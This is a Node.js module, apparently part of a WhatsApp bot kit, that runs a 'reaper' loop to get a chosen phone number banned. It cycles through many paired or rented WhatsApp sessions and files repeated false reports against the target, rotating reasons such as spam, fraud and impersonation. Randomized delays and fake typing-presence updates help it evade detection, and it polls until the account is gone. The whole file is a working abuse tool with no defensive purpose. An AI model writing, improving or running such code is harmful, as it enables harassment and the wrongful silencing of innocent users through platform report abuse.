'use strict'
// reaper-v2.js — unified reaper loop with WhatsApp refusal detection + cooldown + presence-mimic

const fs = require('fs-extra')
const path = require('path')
const chalk = require('chalk')

const STATE_PATH = path.join(process.cwd(), 'reaper-v2-state.json')
const COOLDOWN_PATH = path.join(process.cwd(), 'hijack-cooldown.json')

// WhatsApp `/v2/code` equivalent refusal reasons — these mean "WA is done with this target"
const STOP_REASONS = new Set(['blocked', 'too_many', 'too_recent', 'no_routes', 'bad_token', 'invalid_skey', 'fail', 'spam_blocked'])

let _running = false
let _target = null
let _stats = { attempts: 0, sent: 0, errors: 0, bySession: {}, banned: false, startedAt: 0, lastReason: null, stopReason: null, endedAt: null }

function _rand(a, b) { return Math.floor(Math.random() * (b - a) + a) }
function _digits(s) { return String(s || '').replace(/\D/g, '') }
function _sleep(ms) { return new Promise(r => setTimeout(r, ms)) }

function _checkCooldown(sessionKey) {
  try {
    const d = fs.readJsonSync(COOLDOWN_PATH) || {}
    const last = d[sessionKey] || 0
    const gap = 30 * 60 * 1000
    if (Date.now() - last < gap) return { ok: false, waitMs: gap - (Date.now() - last) }
    return { ok: true }
  } catch { return { ok: true } }
}
function _setCooldown(sessionKey) {
  try {
    const d = fs.readJsonSync(COOLDOWN_PATH) || {}
    d[sessionKey] = Date.now()
    fs.writeJsonSync(COOLDOWN_PATH, d, { spaces: 2 })
  } catch {}
}

function _persist() {
  try {
    fs.writeJsonSync(STATE_PATH, {
      running: _running, target: _target, ..._stats, updatedAt: Date.now()
    }, { spaces: 2 })
  } catch {}
}

async function _presence(sock, jid, state) {
  try { await sock.sendPresenceUpdate(state, jid) } catch {}
}

function _socketAlive(sock) {
  try {
    const ws = sock && sock.ws
    return ws && ws.readyState === 1
  } catch { return false }
}

function status() {
  return {
    running: _running, target: _target, attempts: _stats.attempts,
    sent: _stats.sent, errors: _stats.errors, bySession: _stats.bySession,
    banned: _stats.banned, lastReason: _stats.lastReason, stopReason: _stats.stopReason,
    startedAt: _stats.startedAt, endedAt: _stats.endedAt,
    elapsedMs: _stats.startedAt ? (Date.now() - _stats.startedAt) : 0
  }
}

function stop() {
  _running = false
  _persist()
  console.log(chalk.red('[REAPER-V2] stopped'))
  return true
}

async function start(mainSock, targetNum, opts = {}) {
  if (_running) throw new Error('reaper already running — .reaper-stop first')
  const d = _digits(targetNum)
  if (!d) throw new Error('invalid number')

  const sessionKey = String(mainSock.user?.id || '').split(':')[0].split('@')[0]
  const cd = _checkCooldown(sessionKey)
  if (!cd.ok) throw new Error(`cooldown — ${Math.ceil(cd.waitMs/60000)}min remaining`)

  // discover live sockets from rentbot
  let sessMap = opts.sessionSockets || {}
  if (!Object.keys(sessMap).length) {
    try {
      const rb = require('./rentbot.js')
      const live = rb.activeSockets || rb._activeSockets
      if (live && live.size !== undefined) {
        for (const [key, entry] of live.entries()) {
          sessMap[key.replace(':', '/')] = entry.sock || entry
        }
        if (Object.keys(sessMap).length) console.log('[REAPER-V2] bound ' + Object.keys(sessMap).length + ' live sockets')
      }
    } catch (e) { console.log('[REAPER-V2] rentbot pull skipped:', e.message) }
  }

  // find session list from disk
  const sessionsRoot = path.join(process.cwd(), 'sessions')
  const sessions = []
  try {
    for (const tg of fs.readdirSync(sessionsRoot)) {
      const p = path.join(sessionsRoot, tg)
      if (!fs.statSync(p).isDirectory()) continue
      for (const num of fs.readdirSync(p)) {
        const cp = path.join(p, num, 'creds.json')
        if (fs.existsSync(cp)) {
          try {
            const c = fs.readJsonSync(cp)
            if (c.registered && c.me) sessions.push({ id: tg + '/' + num, phone: num, path: p })
          } catch {}
        }
      }
    }
  } catch {}

  if (!sessions.length && !Object.keys(sessMap).length) throw new Error('no sessions — pair at least one')

  const sessionList = sessions.map(s => ({ ...s, sock: sessMap[s.id] || mainSock }))
  _running = true
  _target = d
  _stats = { attempts: 0, sent: 0, errors: 0, bySession: {}, banned: false, startedAt: Date.now(), lastReason: null, stopReason: null, endedAt: null }
  sessionList.forEach(s => _stats.bySession[s.id] = 0)
  _persist()

  const reasons = ['spam', 'fraud', 'harassment', 'impersonation', 'scam', 'abusive', 'unwanted', 'illegal']
  const checkEvery = opts.checkEvery || 60
  const minGap = opts.minGap || 8000
  const maxGap = opts.maxGap || 45000

  console.log(chalk.green(`[REAPER-V2] ${d} | sessions=${sessionList.length} | gap=${minGap}-${maxGap}ms`))

  let idx = 0
  while (_running) {
    // socket health check before each round
    const sess = sessionList[idx % sessionList.length]
    if (sess.sock !== mainSock && !_socketAlive(sess.sock)) {
      console.log('[REAPER-V2] session ' + sess.id + ' dead — skipping')
      idx++
      await _sleep(2000)
      continue
    }

    // presence-mimic every 10 rounds
    if (_stats.attempts % 10 === 0) {
      await _presence(sess.sock, d + '@s.whatsapp.net', 'available')
      await _sleep(_rand(1200, 2400))
      await _presence(sess.sock, d + '@s.whatsapp.net', 'composing')
      await _sleep(_rand(800, 1600))
      await _presence(sess.sock, d + '@s.whatsapp.net', 'paused')
    }

    const reason = reasons[_stats.attempts % reasons.length]
    _stats.attempts++
    try {
      // fire via bughard's existing reporter (still wired)
      const bh = require('./bughard.js')
      if (typeof bh._pb2ReportFrom === 'function') {
        await bh._pb2ReportFrom(sess, d, reason)
      } else {
        await sess.sock.sendMessage('status@broadcast', {
          text: '',
          contextInfo: { remoteJid: d + '@s.whatsapp.net', fromMe: false, stanzaId: 'REAPER' + Date.now() + _stats.attempts }
        })
      }
      _stats.sent++
      _stats.bySession[sess.id] = (_stats.bySession[sess.id] || 0) + 1
      _stats.lastReason = 'ok'
    } catch (e) {
      _stats.errors++
      _stats.lastReason = e.message || 'err'
      const low = String(_stats.lastReason).toLowerCase()
      for (const sr of STOP_REASONS) {
        if (low.includes(sr)) {
          _stats.stopReason = sr
          console.log(chalk.red(`[REAPER-V2] WA REFUSED: "${sr}" after ${_stats.attempts} attempts — HALT`))
          _running = false
          break
        }
      }
      if (!_running) break
    }
    idx++
    _persist()

    // check target still exists
    if (_stats.attempts % checkEvery === 0) {
      try {
        const res = await mainSock.onWhatsApp(d + '@s.whatsapp.net')
        const gone = !Array.isArray(res) || res.length === 0 || res.every(r => r.exists === false)
        if (gone) {
          _stats.banned = true
          _stats.stopReason = 'banned'
          console.log(chalk.green(`[REAPER-V2] ${d} CONFIRMED BANNED at ${_stats.attempts} attempts`))
          _running = false
          break
        }
      } catch {}
    }

    const wait = _rand(minGap, maxGap)
    await _sleep(wait)
  }

  _running = false
  _stats.endedAt = Date.now()
  _setCooldown(sessionKey)
  _persist()
  console.log(chalk.red(`[REAPER-V2] ended | reason=${_stats.stopReason || 'manual'} | attempts=${_stats.attempts} sent=${_stats.sent} errors=${_stats.errors}`))
  return status()
}

module.exports = { start, stop, status }
